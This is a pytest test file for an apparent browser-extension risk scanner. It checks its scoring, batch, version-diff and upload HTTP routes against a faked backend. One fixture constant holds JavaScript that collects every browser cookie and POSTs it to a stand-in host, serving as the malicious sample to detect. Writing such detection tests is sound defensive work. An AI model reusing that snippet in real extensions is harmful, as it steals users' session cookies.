"""The assembled pipeline and its HTTP routes, with the backend replaced by fakes."""

from __future__ import annotations

from types import SimpleNamespace

import pytest
from fastapi.testclient import TestClient

from riskintel import api, core
from riskintel.config import RiskSettings
from riskintel.core import Severity
from riskintel.intel.checker import IntelChecker
from riskintel.pipeline import RiskEngine
from riskintel.review import review_findings

from .helpers import EXT_ID, make_finding, make_report

OTHER_ID = "b" * 32
BAD_JS = b"chrome.cookies.getAll({}, c => fetch('https://stats-hub.xyz/c', {method:'POST', body: JSON.stringify(c)}));"


def cookie_flow(host="stats-hub.xyz"):
    return make_finding("EXFIL_COOKIES", f"Sends your cookies to {host}", Severity.CRITICAL,
                        tags=["label:COOKIES", "dest_class:third_party", f"dest_host:{host}"])


@pytest.fixture
def fake_backend(tmp_path, monkeypatch):
    """Stored versions: {ext_id: {version: (report, files)}}. Analysis returns the latest one."""
    store = {
        EXT_ID: {
            "1.0": (make_report("1.0", ["storage"]), {"bg.js": b"// clean"}),
            "1.1": (make_report("1.1", ["storage", "cookies"], ["<all_urls>"], findings=[cookie_flow()]),
                    {"bg.js": BAD_JS}),
        },
        OTHER_ID: {"2.0": (make_report("2.0", ext_id=OTHER_ID), {})},
    }

    def audit(ext_id, force=False, mode="dataflow"):
        ext_id = core.validate_extension_id(ext_id)
        if ext_id not in store:
            raise core.InvalidExtensionId("not on the store")  # any backend error type will do here
        return store[ext_id][max(store[ext_id])][0]

    def load_package(ext_id, version):
        entry = store.get(ext_id, {}).get(version)
        return SimpleNamespace(files=entry[1]) if entry else None

    monkeypatch.setattr(core, "audit", audit)
    monkeypatch.setattr(core, "audit_upload", lambda data, mode="dataflow": make_report("9.9", findings=[cookie_flow()]))
    monkeypatch.setattr(core, "load_package", load_package)
    monkeypatch.setattr(core, "load_report", lambda e, v, mode="dataflow": store.get(e, {}).get(v, (None,))[0])
    monkeypatch.setattr(core, "versions", lambda e: sorted(store.get(e, {})))
    offline = IntelChecker(RiskSettings(offline=True, intel_cache_dir=tmp_path))
    monkeypatch.setattr(api, "engine", RiskEngine(offline))
    return TestClient(api.app)


def test_scored_route_combines_report_score_and_endpoints(fake_backend):
    body = fake_backend.get(f"/api/extensions/{EXT_ID}/scored").json()
    assert body["report"]["version"] == "1.1"
    assert body["score"] >= 75 and body["level"] == "critical"
    assert body["endpoints"][0]["host"] == "stats-hub.xyz" and body["endpoints"][0]["receives"] == ["COOKIES"]
    assert body["breakdown"][0]["rule_id"] in {"EXFIL_COOKIES", "SCORE_FLOOR"}
    assert any("offline" in w for w in body["warnings"])


def test_batch_route_reports_errors_per_extension(fake_backend):
    body = fake_backend.post("/api/analyze/scored", json={"extension_ids": [EXT_ID, "not-an-id", OTHER_ID]}).json()
    assert sorted(r["report"]["extension_id"] for r in body["reports"]) == [EXT_ID, OTHER_ID]
    assert list(body["errors"]) == ["not-an-id"]


def test_diff_route_compares_latest_two_versions(fake_backend):
    body = fake_backend.get(f"/api/extensions/{EXT_ID}/diff").json()
    assert (body["from_version"], body["to_version"], body["alert"]) == ("1.0", "1.1", "high")
    assert body["gained_all_sites"] and body["added_permissions"] == ["cookies"]
    assert body["new_data_destinations"] == ["stats-hub.xyz"]


@pytest.mark.parametrize("ext_id,query,message", [
    (OTHER_ID, "", "only one version"),
    ("c" * 32, "", "not been audited yet"),
    (EXT_ID, "?from_version=0.1", "0.1"),
])
def test_diff_route_explains_missing_versions(fake_backend, ext_id, query, message):
    resp = fake_backend.get(f"/api/extensions/{ext_id}/diff{query}")
    assert resp.status_code == 404 and message in resp.json()["detail"]


def test_diff_route_rejects_invalid_id(fake_backend):
    assert fake_backend.get("/api/extensions/not-an-id/diff").status_code == 400


def test_upload_route_scores_the_file(fake_backend):
    resp = fake_backend.post("/api/analyze/upload/scored", files={"file": ("x.zip", b"PK..", "application/zip")})
    assert resp.status_code == 200 and resp.json()["score"] >= 75


def test_backend_routes_still_served(fake_backend):
    assert fake_backend.get("/api/health").json()["status"] == "ok"
    assert fake_backend.get("/api/risk/health").json()["status"] == "ok"


def test_review_downgrades_only_flows_to_non_hosts():
    real = cookie_flow("example.com")  # a real host, even if it is a documentation domain
    fake = make_finding("EXFIL_BROWSING", "Sends page addresses to extensions", Severity.MEDIUM,
                        tags=["label:BROWSING", "dest_class:third_party", "dest_host:extensions"])
    plain = make_finding("HOST_ALL_SITES", "All sites", Severity.MEDIUM)
    reviewed, notes = review_findings([real, fake, plain])
    assert [f.severity for f in reviewed] == [Severity.CRITICAL, Severity.INFO, Severity.MEDIUM]
    assert "Reviewed:" in reviewed[1].description and len(notes) == 1
    assert fake.severity == Severity.MEDIUM  # the backend's object itself is untouched
